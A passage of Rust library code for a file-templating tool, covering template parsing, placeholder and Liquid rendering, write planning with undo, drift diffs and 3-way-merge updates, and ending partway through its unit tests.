use crate::output_target::OutputTarget;
use crate::utils::*;
use crate::*;
use colored::Colorize;
use indexmap::IndexMap;
use promptly::prompt;
use serde::{Deserialize, Serialize};
use std::{
    collections::{BTreeMap, HashMap, HashSet},
    fs,
    path::{Path, PathBuf},
};
pub mod options;

pub const KEYWORDS_REGEX: &str = r"\{\{\$.*?\}\}";

/// Result of a full extraction (`extract_inner`): the rendered files, the
/// fully-resolved keyword map, an [`UndoLog`] of every write, and the resolved
/// project root (`None` when the template sets none).
type ExtractResult = (
    Vec<RenderedFile>,
    HashMap<String, String>,
    UndoLog,
    Option<String>,
);

#[derive(Debug, Clone, Deserialize, Serialize)]
#[serde(default)]
pub struct Options {
    pub git: bool,
    pub use_liquid: Option<bool>,
    pub json_data: Option<serde_json::Value>,
    pub project_root: String,
}

/// A rendered file containing its destination path and evaluated content.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RenderedFile {
    /// Evaluated destination path (or URI target like `stdout://`, `clipboard://`).
    pub path: String,
    /// Evaluated content after keyword substitution and Liquid rendering.
    pub content: String,
}

impl RenderedFile {
    /// Creates a new `RenderedFile`.
    pub fn new(path: String, content: String) -> Self {
        Self { path, content }
    }

    /// Creates a new `RenderedFile` from any types converting into `String`.
    pub fn create(path: impl Into<String>, content: impl Into<String>) -> Self {
        Self {
            path: path.into(),
            content: content.into(),
        }
    }
}

/// Whether a file would change if the template were applied now. Produced by
/// [`Template::diff`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum DiffStatus {
    /// The file does not exist yet; the template would create it.
    New,
    /// The file exists but differs from what the template would produce.
    Modified,
    /// The file already matches what the template would produce.
    Unchanged,
    /// A non-filesystem target (`stdout://`, `clipboard://`, …): nothing on disk
    /// to compare against.
    Skipped,
}

/// One file's drift, as reported by [`Template::diff`].
#[derive(Debug, Clone)]
pub struct FileDiff {
    /// The entry's target, as written in the template after rendering.
    pub path: String,
    /// Whether the file is new, modified, unchanged, or skipped.
    pub status: DiffStatus,
    /// Current on-disk content (empty for `New` and `Skipped`).
    pub before: String,
    /// Content the template would produce (empty for `Skipped`).
    pub after: String,
}

impl FileDiff {
    /// The change as a unified diff, or `None` when there is nothing to show
    /// (`Unchanged` or `Skipped`).
    pub fn unified(&self) -> Option<String> {
        match self.status {
            DiffStatus::Unchanged | DiffStatus::Skipped => None,
            DiffStatus::New | DiffStatus::Modified => {
                Some(diffy::create_patch(&self.before, &self.after).to_string())
            }
        }
    }
}

/// Outcome of applying a template to one existing file. Produced by
/// [`Template::update`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum UpdateStatus {
    /// The file did not exist and would be created.
    Created,
    /// An overwrite-mode file whose template change merged cleanly over local edits.
    Merged,
    /// Written through its write mode (overwrite with no local edits, or a
    /// non-overwrite mode re-applied).
    Updated,
    /// The 3-way merge could not reconcile template and local changes; the
    /// content carries conflict markers.
    Conflict,
    /// The file already matches what the template would produce.
    Unchanged,
    /// A non-filesystem target (`stdout://`, `clipboard://`, …): nothing to update.
    Skipped,
}

/// One file's planned update, as computed by [`Template::update`]. Nothing is
/// written: `content` is what the caller should write for a non-terminal status.
#[derive(Debug, Clone)]
pub struct FileUpdate {
    /// The entry's target, as written in the template after rendering.
    pub path: String,
    /// The outcome.
    pub status: UpdateStatus,
    /// The content to write (empty for `Unchanged`/`Skipped`). For `Conflict`
    /// this includes merge conflict markers.
    pub content: String,
}

impl Template {
    /// Plans how applying this template now would change an existing project,
    /// **without writing anything**. For each file it performs a 3-way merge —
    /// `baseline` (what the template produced at generation) vs the file on disk
    /// vs what the template produces now — so the template's own changes are
    /// applied while local edits are preserved (conflict markers on a clash).
    /// Non-overwrite write modes are re-applied against the current file, and
    /// missing files are created. The caller writes each [`FileUpdate`] and can
    /// then refresh the baseline from a fresh [`Self::render`].
    pub fn update(
        &self,
        context: &Context,
        baseline: &BTreeMap<String, String>,
    ) -> crate::Result<Vec<FileUpdate>> {
        self.update_with_keywords(context, baseline)
            .map(|(updates, _rendered, _keywords)| updates)
    }

    /// Like [`Template::update`], but also returns the template's freshly rendered
    /// files (the new baseline) and the fully-resolved keyword map — including any
    /// value entered at an interactive `:read` prompt the updated template now
    /// requires — both from the **same** render. This lets the caller refresh the
    /// baseline and record the new answers in the lock without rendering a second
    /// time, which would prompt the user again.
    #[allow(clippy::type_complexity)]
    pub fn update_with_keywords(
        &self,
        context: &Context,
        baseline: &BTreeMap<String, String>,
    ) -> crate::Result<(Vec<FileUpdate>, Vec<RenderedFile>, HashMap<String, String>)> {
        let (rendered, keywords, _options) = self.render_inner(context)?;
        let sources = self.files.as_deref().unwrap_or_default();

        let mut updates = Vec::with_capacity(rendered.len());
        for (file, src) in rendered.iter().zip(sources.iter()) {
            let target = OutputTarget::from_path(&file.path);
            let Some(path) = target.expanded_path() else {
                updates.push(FileUpdate {
                    path: file.path.clone(),
                    status: UpdateStatus::Skipped,
                    content: String::new(),
                });
                continue;
            };
            let mode = src.mode();
            let theirs = match fs::read_to_string(&path) {
                Ok(contents) => Some(contents),
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => None,
                Err(e) => return Err(crate::Error::Io(e)),
            };

            // What the template produces now for this file: the full rendered
            // content for overwrite, or the mode re-applied to disk otherwise.
            let ours = if !mode.reads_existing() {
                file.content.clone()
            } else {
                let anchor = src
                    .anchor
                    .as_deref()
                    .map(|a| Keywords::unescape(&Keywords::replace_keywords(&keywords, a)));
                let marker = src
                    .marker
                    .as_deref()
                    .map(|m| Keywords::unescape(&Keywords::replace_keywords(&keywords, m)));
                mode.apply(
                    theirs.as_deref(),
                    &file.content,
                    anchor.as_deref(),
                    src.position(),
                    marker.as_deref(),
                )
                .map_err(|message| crate::Error::PatchApply {
                    path: file.path.clone(),
                    message,
                })?
            };

            let (status, content) = match theirs {
                // Not on disk: the template would create it.
                None => (UpdateStatus::Created, ours),
                Some(theirs) if ours == theirs => (UpdateStatus::Unchanged, theirs),
                // Non-overwrite modes already merge into the existing file by
                // design, so the re-applied result is the update.
                Some(_) if mode.reads_existing() => (UpdateStatus::Updated, ours),
                // Overwrite: 3-way merge so local edits survive the template change.
                Some(theirs) => {
                    let base = baseline.get(&file.path).cloned().unwrap_or_default();
                    match diffy::merge(&base, &theirs, &ours) {
                        Ok(m) => (UpdateStatus::Merged, m),
                        Err(m) => (UpdateStatus::Conflict, m),
                    }
                }
            };
            updates.push(FileUpdate {
                path: file.path.clone(),
                status,
                content,
            });
        }
        Ok((updates, rendered, keywords))
    }
}

impl std::str::FromStr for Template {
    type Err = crate::Error;

    /// Parses a template from a TOML string, so `toml_str.parse::<Template>()` works.
    fn from_str(toml_str: &str) -> crate::Result<Self> {
        let template: Self = toml::from_str(toml_str)?;
        Ok(template)
    }
}

impl Template {
    /// Parses a template from a TOML string.
    ///
    /// # Example
    /// ```rust
    /// use spark::Template;
    ///
    /// let toml = r#"
    /// [[files]]
    /// path = "hello.txt"
    /// content = "Hello {{$NAME}}"
    /// "#;
    /// let template = Template::from_str(toml).unwrap();
    /// ```
    #[allow(clippy::should_implement_trait)]
    pub fn from_str(toml_str: &str) -> crate::Result<Self> {
        <Self as std::str::FromStr>::from_str(toml_str)
    }

    /// Reads and parses a template from a TOML file path.
    pub fn from_file(path: impl AsRef<Path>) -> crate::Result<Self> {
        let path_ref = path.as_ref();
        let content = fs::read_to_string(path_ref).map_err(|e| {
            if e.kind() == std::io::ErrorKind::NotFound {
                crate::Error::InvalidPath(path_ref.to_path_buf())
            } else {
                crate::Error::Io(e)
            }
        })?;
        Self::from_str(&content)
    }

    /// Creates an empty `Template` builder.
    pub fn builder() -> Self {
        Self {
            info: None,
            options: None,
            hooks: None,
            files: Some(Vec::new()),
        }
    }

    /// Adds a file entry to the template.
    pub fn with_file(mut self, file: File) -> Self {
        if let Some(ref mut files) = self.files {
            files.push(file);
        } else {
            self.files = Some(vec![file]);
        }
        self
    }

    /// Sets information metadata on the template.
    pub fn with_info(mut self, info: Information) -> Self {
        self.info = Some(info);
        self
    }

    /// Sets options on the template.
    pub fn with_options(mut self, options: Options) -> Self {
        self.options = Some(options);
        self
    }

    pub fn set_info(&mut self, info: Information) {
        self.info = Some(info);
    }

    pub fn set_files(&mut self, files: Vec<File>) {
        self.files = Some(files);
    }

    pub fn set_options(&mut self, options: Options) {
        self.options = Some(options);
    }

    pub fn dump_options(&self) -> Option<Options> {
        self.options.clone()
    }

    /// Generates a template at `dest` from every file under the current directory.
    pub fn generate(dest: &str) -> crate::Result<()> {
        Self::generate_from(Path::new("./"), dest)
    }

    /// Generates a template at `dest` from the current directory, writing the
    /// supplied `[options]` into it (`None` omits the `[options]` table).
    pub fn generate_with(dest: &str, options: Option<Options>) -> crate::Result<()> {
        Self::generate_from_with(Path::new("./"), dest, options)
    }

    /// Generates a template at `dest` from every file under `source`.
    /// Paths in the template are relative to `source`.
    pub fn generate_from(source: &Path, dest: &str) -> crate::Result<()> {
        Self::generate_from_with(source, dest, None)
    }

    /// Generates a template at `dest` from every file under `source`, writing
    /// the supplied `[options]` into it (`None` omits the `[options]` table).
    /// Paths in the template are relative to `source`.
    pub fn generate_from_with(
        source: &Path,
        dest: &str,
        options: Option<Options>,
    ) -> crate::Result<()> {
        let dest_abs = fs::canonicalize(dest).ok();
        let prefix = source.to_string_lossy().to_string();
        let files: Vec<File> = list_files(source)
            .unwrap_or_default()
            .into_iter()
            // Never capture the template file we are about to write.
            .filter(|file| dest_abs.is_none() || fs::canonicalize(file).ok() != dest_abs)
            .filter_map(|file| {
                let content = match fs::read_to_string(&file) {
                    Ok(c) => c,
                    Err(_) => return None,
                };

                if content.contains('\0') {
                    return None;
                }

                // Escape any placeholder-looking text so the generated
                // template reproduces the captured files verbatim.
                // Template paths always use '/' so a template generated on
                // Windows renders on any platform.
                let relative = file
                    .strip_prefix(&prefix)
                    .unwrap_or(&file)
                    .trim_start_matches(['/', '\\'])
                    .replace('\\', "/");
                Some(File::new(
                    Keywords::escape(&relative),
                    Keywords::escape(&content),
                ))
            })
            .collect();

        let template = Self {
            info: None,
            hooks: None,
            files: Some(files),
            options,
        };

        let toml_string = toml::to_string_pretty(&template)?;

        write_content(dest, &toml_string).map_err(|e| crate::Error::OutputWrite {
            path: dest.to_string(),
            message: e.to_string(),
        })?;

        eprintln!(
            "{}: Template successfully generated at {}",
            "Success".green().bold(),
            dest
        );
        Ok(())
    }

    /// Renders `string` as a Liquid template with no globals in scope.
    pub fn liquify(string: &str) -> std::result::Result<String, liquid::Error> {
        Self::liquify_with(string, &liquid::Object::new())
    }

    /// Renders `string` as a Liquid template with `globals` available as
    /// top-level variables (e.g. the template's own `info`/`options` metadata).
    pub fn liquify_with(
        string: &str,
        globals: &liquid::Object,
    ) -> std::result::Result<String, liquid::Error> {
        let parser = liquid::ParserBuilder::with_stdlib().build()?;
        parser.parse(string)?.render(globals)
    }

    /// Builds the keyword/value pairs exposing the template's own `[info]` and
    /// `[options]` metadata as `{{$INFO_*}}` / `{{$OPTIONS_*}}` placeholders.
    /// Used both to seed the keyword map and (indirectly) to document the
    /// available tokens.
    fn metadata_keywords(info: &Option<Information>, options: &Options) -> Vec<(String, String)> {
        let mut pairs = Vec::new();
        if let Some(info) = info {
            if let Some(name) = &info.name {
                pairs.push((Keywords::from("INFO_NAME", None), name.clone()));
            }
            if let Some(author) = &info.author {
                pairs.push((Keywords::from("INFO_AUTHOR", None), author.clone()));
            }
            if let Some(description) = &info.description {
                pairs.push((
                    Keywords::from("INFO_DESCRIPTION", None),
                    description.clone(),
                ));
            }
        }
        pairs.push((Keywords::from("OPTIONS_GIT", None), options.git.to_string()));
        pairs.push((
            Keywords::from("OPTIONS_USE_LIQUID", None),
            options.use_liquid.unwrap_or(false).to_string(),
        ));
        pairs
    }

    /// Builds the Liquid globals object exposing the template's own `[info]` and
    /// `[options]` metadata as the `info` and `options` variables, so templates
    /// can branch on them (e.g. `{% if options.git %}`).
    fn metadata_globals(info: &Option<Information>, options: &Options) -> liquid::Object {
        use liquid::model::Value;

        let info = info.clone().unwrap_or_default();

        let mut info_obj = liquid::Object::new();
        info_obj.insert("name".into(), Value::scalar(info.name.unwrap_or_default()));
        info_obj.insert(
            "author".into(),
            Value::scalar(info.author.unwrap_or_default()),
        );
        info_obj.insert(
            "description".into(),
            Value::scalar(info.description.unwrap_or_default()),
        );

        let mut options_obj = liquid::Object::new();
        options_obj.insert("git".into(), Value::scalar(options.git));
        options_obj.insert(
            "use_liquid".into(),
            Value::scalar(options.use_liquid.unwrap_or(false)),
        );

        let mut globals = liquid::Object::new();
        globals.insert("info".into(), Value::Object(info_obj));
        globals.insert("options".into(), Value::Object(options_obj));
        globals
    }

    /// Resolves the project name if `{{$PROJECTNAME}}` is referenced by the file,
    /// its path, or `options.project_root`, prompting when interactive.
    ///
    /// Only the keyword map is updated; `project_root` keeps its template form and
    /// is substituted once every keyword is known (see `render_inner`), so values
    /// such as `"{{$PROJECTNAME}}-api"` or `"/abs/{{$PROJECTNAME}}"` work as written.
    pub fn resolve_project_name(
        keywords: &mut HashMap<String, String>,
        options: &Options,
        file: &File,
        interactive: bool,
    ) -> crate::Result<String> {
        let trimmed_content = file.content.trim();
        let trimmed_path = file.path.trim();
        let trimmed_project_root = options.project_root.trim();

        if trimmed_content.contains("{{$PROJECTNAME}}")
            || trimmed_path.contains("{{$PROJECTNAME}}")
            || trimmed_project_root.contains("{{$PROJECTNAME}}")
        {
            if let Some(existing) = keywords.get("{{$PROJECTNAME}}") {
                if !existing.is_empty() {
                    return Ok(existing.clone());
                }
            }

            if !interactive {
                return Err(crate::Error::MissingVariable("PROJECTNAME".to_string()));
            }

            let project_name: String =
                prompt("Project name").map_err(|e| crate::Error::Prompt(e.to_string()))?;

            keywords.insert("{{$PROJECTNAME}}".to_string(), project_name.clone());
            Ok(project_name)
        } else {
            Ok(String::new())
        }
    }

    fn prepare_file_content(
        file_content: &str,
        file_path: &str,
        keywords: &HashMap<String, String>,
        options: &Options,
        globals: &liquid::Object,
    ) -> std::result::Result<(String, String), String> {
        let output = Keywords::replace_keywords(keywords, file_content);
        let path = Keywords::replace_keywords(keywords, file_path);

        let final_output = if options.use_liquid.unwrap_or(false) {
            Self::liquify_with(&output, globals).map_err(|e| format!("Liquid error: {}", e))?
        } else {
            output
        };

        Ok((Keywords::unescape(&path), Keywords::unescape(&final_output)))
    }

    /// Inner rendering pipeline. Returns rendered files **and** the fully-resolved
    /// keyword map so callers that need the resolved values (e.g. `extract`) can
    /// obtain them without a second placeholder-scan pass.
    fn render_inner(
        &self,
        context: &Context,
    ) -> crate::Result<(Vec<RenderedFile>, HashMap<String, String>, Options)> {
        let re = Keywords::regex();
        let options = self.options.clone().unwrap_or_default();
        let json_data = context
            .json_data
            .clone()
            .or_else(|| options.json_data.clone())
            .unwrap_or(serde_json::Value::Null);

        let mut keywords = context.keywords.clone();
        let files = self.files.as_deref().unwrap_or_default();
        let mut rendered = Vec::with_capacity(files.len());
        let mut project = String::new();
        let mut active_options = options;

        // Expose the template's own `[info]`/`[options]` metadata: as
        // `{{$INFO_*}}` / `{{$OPTIONS_*}}` keywords (for every file, path, and
        // anchor/marker) and as Liquid `info`/`options` variables. Existing
        // keys (env, `[Keywords]`, `--from`) are left untouched.
        for (key, value) in Self::metadata_keywords(&self.info, &active_options) {
            keywords.entry(key).or_insert(value);
        }
        let globals = Self::metadata_globals(&self.info, &active_options);

        for file in files {
            // Scan content, path, and (for patch modes) anchor/marker so a
            // placeholder that appears *only* in anchor/marker is still resolved
            // or prompted. '\n' between parts keeps a trailing `{{$` in one part
            // from fusing with a leading `}}` in the next into a false token.
            let mut scan = format!("{}\n{}", file.content, file.path);
            if let Some(anchor) = &file.anchor {
                scan.push('\n');
                scan.push_str(anchor);
            }
            if let Some(marker) = &file.marker {
                scan.push('\n');
                scan.push_str(marker);
            }
            Fns::find_and_resolve(
                &scan,
                &mut keywords,
                re,
                &json_data,
                context.interactive,
                context.on_missing,
            )?;

            if project.is_empty() {
                project = Self::resolve_project_name(
                    &mut keywords,
                    &active_options,
                    file,
                    context.interactive,
                )?;
            }

            let (path, final_output) = Self::prepare_file_content(
                &file.content,
                &file.path,
                &keywords,
                &active_options,
                &globals,
            )
            .map_err(crate::Error::Custom)?;

            rendered.push(RenderedFile {
                path,
                content: final_output,
            });
        }

        // `project_root` may reference `{{$PROJECTNAME}}` or any other keyword;
        // resolve it with the final keyword map so the git hook sees a real path.
        active_options.project_root =
            Keywords::replace_keywords(&keywords, &active_options.project_root);

        Ok((rendered, keywords, active_options))
    }

    /// Pure in-memory rendering of the template with the provided [`Context`].
    /// Does NOT perform side effects (does not write files or init git repo).
    ///
    /// # Example
    /// ```rust
    /// use spark::{Template, Context};
    ///
    /// let template = Template::from_str(r#"
    /// [[files]]
    /// path = "{{$SLUG}}/greeting.txt"
    /// content = "Hello {{$NAME}}!"
    /// "#).unwrap();
    ///
    /// let ctx = Context::new()
    ///     .with_var("SLUG", "myapp")
    ///     .with_var("NAME", "World")
    ///     .non_interactive();
    ///
    /// let rendered = template.render(&ctx).unwrap();
    /// assert_eq!(rendered.len(), 1);
    /// assert_eq!(rendered[0].path, "myapp/greeting.txt");
    /// assert_eq!(rendered[0].content, "Hello World!");
    /// ```
    pub fn render(&self, context: &Context) -> crate::Result<Vec<RenderedFile>> {
        let (rendered, _keywords, _options) = self.render_inner(context)?;
        Ok(rendered)
    }

    /// Plans every write without touching disk: for each rendered entry resolves
    /// its target and computes the exact bytes that would be written, applying
    /// the entry's write mode against the current on-disk content (or an earlier
    /// planned merge for the same path). File targets are keyed by expanded path
    /// so repeated merges on one file accumulate; non-file sinks keep their
    /// order. Shared by [`Self::extract_inner`] (which then writes the plan) and
    /// [`Self::diff`] (which compares it to disk).
    #[allow(clippy::type_complexity)]
    fn plan_writes(
        &self,
        rendered: &[RenderedFile],
        sources: &[File],
        keywords: &HashMap<String, String>,
    ) -> crate::Result<(
        IndexMap<String, (OutputTarget, String, String)>,
        Vec<(OutputTarget, String, String)>,
    )> {
        // File targets are keyed by expanded path so several entries patching the
        // same file build on each other in memory; stdout/stderr/clipboard sinks
        // are planned in order.
        let mut file_plan: IndexMap<String, (OutputTarget, String, String)> = IndexMap::new();
        let mut sink_plan: Vec<(OutputTarget, String, String)> = Vec::new();

        for (file, src) in rendered.iter().zip(sources.iter()) {
            let target = OutputTarget::from_path(&file.path);
            let mode = src.mode();

            match target.expanded_path() {
                Some(path) => {
                    let key = path.to_string_lossy().into_owned();
                    let content = if !mode.reads_existing() {
                        file.content.clone()
                    } else {
                        // Base content: a merge already planned for this path (so
                        // repeated patches on one file accumulate), else what is on
                        // disk. A missing file is valid "no content"; any other read
                        // error surfaces rather than silently discarding the file.
                        let existing = if let Some((_, planned, _)) = file_plan.get(&key) {
                            Some(planned.clone())
                        } else {
                            match fs::read_to_string(&path) {
                                Ok(contents) => Some(contents),
                                Err(e) if e.kind() == std::io::ErrorKind::NotFound => None,
                                Err(e) => {
                                    return Err(crate::Error::PatchApply {
                                        path: file.path.clone(),
                                        message: format!(
                                            "cannot read existing file to patch it: {e}"
                                        ),
                                    });
                                }
                            }
                        };
                        // Anchor/marker may carry placeholders; resolve with the
                        // final keyword map.
                        let anchor = src
                            .anchor
                            .as_deref()
                            .map(|a| Keywords::unescape(&Keywords::replace_keywords(keywords, a)));
                        let marker = src
                            .marker
                            .as_deref()
                            .map(|m| Keywords::unescape(&Keywords::replace_keywords(keywords, m)));
                        mode.apply(
                            existing.as_deref(),
                            &file.content,
                            anchor.as_deref(),
                            src.position(),
                            marker.as_deref(),
                        )
                        .map_err(|message| crate::Error::PatchApply {
                            path: file.path.clone(),
                            message,
                        })?
                    };
                    file_plan.insert(key, (target, content, file.path.clone()));
                }
                None => {
                    // Non-file targets (stdout://, clipboard://, …) have nothing to
                    // merge into; write the rendered fragment as-is.
                    sink_plan.push((target, file.content.clone(), file.path.clone()));
                }
            }
        }
        Ok((file_plan, sink_plan))
    }

    /// Renders, writes every file to its sink, and runs the git hook.
    /// Returns rendered files, the fully-resolved keyword map, and an
    /// [`UndoLog`] recording every filesystem write so it can be reversed.
    fn extract_inner(&self, context: &Context) -> crate::Result<ExtractResult> {
        let (rendered, keywords, options) = self.render_inner(context)?;
        // `rendered` is produced from `self.files` in order, so index-for-index
        // the two line up; zip them to recover each entry's write mode.
        let sources = self.files.as_deref().unwrap_or_default();

        if !context.allow_outside {
            if let Some(unsafe_file) = rendered
                .iter()
                .find(|f| OutputTarget::from_path(&f.path).escapes_cwd())
            {
                return Err(crate::Error::UnsafePath(unsafe_file.path.clone()));
            }
        }

        if !context.force {
            // Only overwrite-mode entries are guarded against clobbering an
            // existing file; patch modes exist precisely to edit files that are
            // already on disk.
            let existing: Vec<String> = rendered
                .iter()
                .zip(sources.iter())
                .filter(|(_, src)| src.mode() == FileMode::Overwrite)
                .filter(|(f, _)| OutputTarget::from_path(&f.path).exists())
                .map(|(f, _)| f.path.clone())
                .collect();

            if !existing.is_empty() {
                if !context.interactive {
                    return Err(crate::Error::FileExists(existing));
                }
                eprintln!(
                    "\n{}: the following file(s) already exist:\n  {}",
                    "warning".yellow().bold(),
                    existing.join("\n  ")
                );
                let overwrite: bool = promptly::prompt_default("Overwrite them?", false)
                    .map_err(|e| crate::Error::Prompt(e.to_string()))?;
                if !overwrite {
                    return Err(crate::Error::FileExists(existing));
                }
            }
        }

        // Phase 1 — plan every write without touching disk, so a failure in any
        // patch merge aborts before a single file is written (the same
        // "validate everything first" guarantee overwrite mode already had).
        // Shared with `diff`, which compares the same plan against disk.
        let (file_plan, sink_plan) = self.plan_writes(&rendered, sources, &keywords)?;

        // Phase 2 — commit the planned writes now that every merge succeeded,
        // snapshotting each file target's prior content first so the extraction
        // can be reversed later.
        let mut undo = UndoLog::new();
        // Directories that do not yet exist but will be created to hold the
        // files below, so undo can remove them. Collected across all targets
        // (deduped) and checked against the disk *before* any write, so a
        // directory the user already had is never recorded.
        let mut created_dirs: HashSet<PathBuf> = HashSet::new();
        for (target, content, display) in file_plan.values().chain(sink_plan.iter()) {
            let snapshot = if let Some(path) = target.expanded_path() {
                // Record an absolute path so undo works from any directory,
                // even for a file that does not exist yet.
                let abs = if path.is_absolute() {
                    path.clone()
                } else {
                    std::env::current_dir()
                        .map(|cwd| cwd.join(&path))
                        .unwrap_or_else(|_| path.clone())
                };
                // Walk up from the file's parent, recording each ancestor that
                // does not exist yet and stopping at the first that does — so we
                // record exactly the directories this extraction will create.
                let mut ancestor = abs.parent();
                while let Some(dir) = ancestor {
                    if dir.as_os_str().is_empty() || dir.exists() || created_dirs.contains(dir) {
                        break;
                    }
                    created_dirs.insert(dir.to_path_buf());
                    ancestor = dir.parent();
                }
                match fs::read_to_string(&path) {
                    Ok(existing) => Some((abs, Some(existing))),
                    Err(e) if e.kind() == std::io::ErrorKind::NotFound => Some((abs, None)),
                    // An unreadable existing file (e.g. non-UTF-8) cannot be
                    // safely snapshotted; leave it untracked rather than risk a
                    // destructive restore on undo.
                    Err(_) => None,
                }
            } else {
                // Non-file sinks (stdout://, clipboard://, …) have nothing to undo.
                None
            };

            target
                .write(content)
                .map_err(|e| crate::Error::OutputWrite {
                    path: display.clone(),
                    message: e.to_string(),
                })?;

            if let Some((path, previous)) = snapshot {
                undo.push(UndoEntry::new(path, previous));
            }
        }
        for dir in created_dirs {
            undo.push_dir(dir);
        }

        // The resolved project root (empty when the template sets none) tells
        // the caller where the generated project lives — e.g. where to run post
        // hooks, mirroring how git init runs inside it.
        let project_root = {
            let root = options.project_root.trim();
            (!root.is_empty()).then(|| root.to_string())
        };

        if self.options.is_some() {
            options.handle();
        }

        Ok((rendered, keywords, undo, project_root))
    }

    /// Renders the template and writes all files to their target sinks (filesystem,
    /// `stdout://`, `stderr://`, or `clipboard://`), handling git repository initialization
    /// if enabled in template options.
    pub fn extract_with_context(&self, context: &Context) -> crate::Result<Vec<RenderedFile>> {
        let (rendered, _keywords, _undo, _project_root) = self.extract_inner(context)?;
        Ok(rendered)
    }

    /// Renders the template and compares the result against what is on disk
    /// **without writing anything**. Each returned [`FileDiff`] reports whether
    /// the file would be created, modified, or already matches; non-filesystem
    /// targets (`stdout://`, `clipboard://`, …) are reported as skipped. Values
    /// are supplied through `context` exactly as for generation, so a project can
    /// be checked for drift after its template changes.
    pub fn diff(&self, context: &Context) -> crate::Result<Vec<FileDiff>> {
        let (rendered, keywords, _options) = self.render_inner(context)?;
        let sources = self.files.as_deref().unwrap_or_default();
        let (file_plan, sink_plan) = self.plan_writes(&rendered, sources, &keywords)?;

        let mut diffs = Vec::with_capacity(file_plan.len() + sink_plan.len());
        for (target, planned, display) in file_plan.values() {
            // `plan_writes` only inserts file targets with an expanded path.
            let Some(path) = target.expanded_path() else {
                continue;
            };
            let (status, before) = match fs::read_to_string(&path) {
                Ok(current) if &current == planned => (DiffStatus::Unchanged, current),
                Ok(current) => (DiffStatus::Modified, current),
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
                    (DiffStatus::New, String::new())
                }
                Err(e) => return Err(crate::Error::Io(e)),
            };
            diffs.push(FileDiff {
                path: display.clone(),
                status,
                before,
                after: planned.clone(),
            });
        }
        // Non-file sinks have nothing on disk to compare against.
        for (_target, _content, display) in &sink_plan {
            diffs.push(FileDiff {
                path: display.clone(),
                status: DiffStatus::Skipped,
                before: String::new(),
                after: String::new(),
            });
        }
        Ok(diffs)
    }

    /// Like [`Template::extract_with_context`], but also returns an [`UndoLog`]
    /// capturing every filesystem write (each file's path and its prior
    /// content) so the extraction can later be reversed with
    /// [`UndoLog::apply`], and the resolved project root (`None` when the
    /// template sets none) so the caller can act inside the generated project
    /// — for example to run post hooks there. Non-file sinks (`stdout://`,
    /// `clipboard://`, …) are not recorded.
    pub fn extract_with_undo(
        &self,
        context: &Context,
    ) -> crate::Result<(Vec<RenderedFile>, UndoLog, Option<String>)> {
        let (rendered, _keywords, undo, project_root) = self.extract_inner(context)?;
        Ok((rendered, undo, project_root))
    }

    /// Like [`Template::extract_with_undo`], but also returns the fully-resolved
    /// keyword map — including values entered at interactive `:read` prompts and
    /// the resolved `{{$PROJECTNAME}}`. This lets a caller record exactly what
    /// was answered (for example into a lock file) from the **same** render,
    /// rather than rendering a second time, which would prompt the user again.
    #[allow(clippy::type_complexity)]
    pub fn extract_with_undo_and_keywords(
        &self,
        context: &Context,
    ) -> crate::Result<(
        Vec<RenderedFile>,
        HashMap<String, String>,
        UndoLog,
        Option<String>,
    )> {
        self.extract_inner(context)
    }

    /// Legacy extraction method for backwards compatibility with tests and
    /// older library callers.
    ///
    /// Builds an interactive [`Context`] from `keywords`, runs
    /// [`Template::extract_with_context`], and copies every keyword resolved
    /// during rendering (prompts, JSON lookups) back into the caller's map.
    ///
    /// # Security
    ///
    /// For backwards compatibility this shim does **not** enforce the
    /// outside-the-working-directory guard: it is equivalent to
    /// [`Context::allow_outside(true)`](Context::allow_outside), so an absolute
    /// or `..` destination is written without objection. The CLI does not use
    /// this method. When rendering a template you did not author (shared,
    /// downloaded, or built with `--from-github`), use
    /// [`Template::extract_with_context`] with the default
    /// `allow_outside(false)` so that a template cannot write outside the
    /// working directory.
    pub fn extract(
        &mut self,
        keywords: &mut HashMap<String, String>,
    ) -> std::result::Result<(), String> {
        // Preserve the historically permissive behaviour of this deprecated
        // shim; the escape guard is enforced on the `extract_with_context`
        // path, which is what the CLI and modern callers use.
        let context = Context::from(keywords.clone()).allow_outside(true);
        let (_rendered, resolved_keywords, _undo, _project_root) =
            self.extract_inner(&context).map_err(|e| e.to_string())?;

        for (k, v) in resolved_keywords {
            keywords.entry(k).or_insert(v);
        }

        Ok(())
    }

    /// Returns the `[info]` section formatted for display, one `Label: value`
    /// line per field that is present. Returns `None` when there is no info
    /// or every field is missing.
    pub fn info_summary(&self) -> Option<String> {
        let information = self.info.as_ref()?;
        let fields = [
            ("Name", &information.name),
            ("Description", &information.description),
            ("Author", &information.author),
        ];
        let lines: Vec<String> = fields
            .iter()
            .filter_map(|(label, value)| {
                value
                    .as_ref()
                    .map(|v| format!("{}: {}", label.yellow(), v.bold().green()))
            })
            .collect();
        if lines.is_empty() {
            None
        } else {
            Some(lines.join("\n"))
        }
    }

    pub fn show_info(template: &Self) {
        if let Some(summary) = template.info_summary() {
            eprintln!("{}\n", summary);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashMap;
    use std::fs;

    #[test]
    fn liquify_errors_on_unknown_variable() {
        let result = Template::liquify("Hello {{ name }}!");
        assert!(result.is_err());
    }

    #[test]
    fn liquify_renders_literal_text() {
        let output = Template::liquify("Hello spark!").unwrap();
        assert_eq!(output, "Hello spark!");
    }

    #[test]
    fn liquify_applies_stdlib_filters() {
        let output = Template::liquify("{{ 'hello' | upcase }}").unwrap();
        assert_eq!(output, "HELLO");
    }

    #[test]
    fn set_info_files_and_options() {
        let mut template = Template {
            info: None,
            options: None,
            hooks: None,
            files: None,
        };

        template.set_info(Information {
            name: Some("demo".into()),
            author: Some("author".into()),
            description: Some("desc".into()),
        });
        template.set_files(vec![File::new("a.txt".into(), "hi".into())]);
        template.set_options(Options {
            git: true,
            use_liquid: Some(false),
            json_data: None,
            project_root: "proj".into(),
        });

        assert_eq!(
            template.info.as_ref().unwrap().name.as_deref(),
            Some("demo")
        );
        assert_eq!(template.files.as_ref().unwrap().len(), 1);
        let options = template.dump_options().unwrap();
        assert!(options.git);
        assert_eq!(options.project_root, "proj");
    }

    #[test]
    fn resolve_project_name_without_placeholder_is_noop() {
        let mut keywords = HashMap::new();
        let options = Options::default();
        let file = File::new("test.txt".into(), "hello world".into());

        let result = Template::resolve_project_name(&mut keywords, &options, &file, true).unwrap();
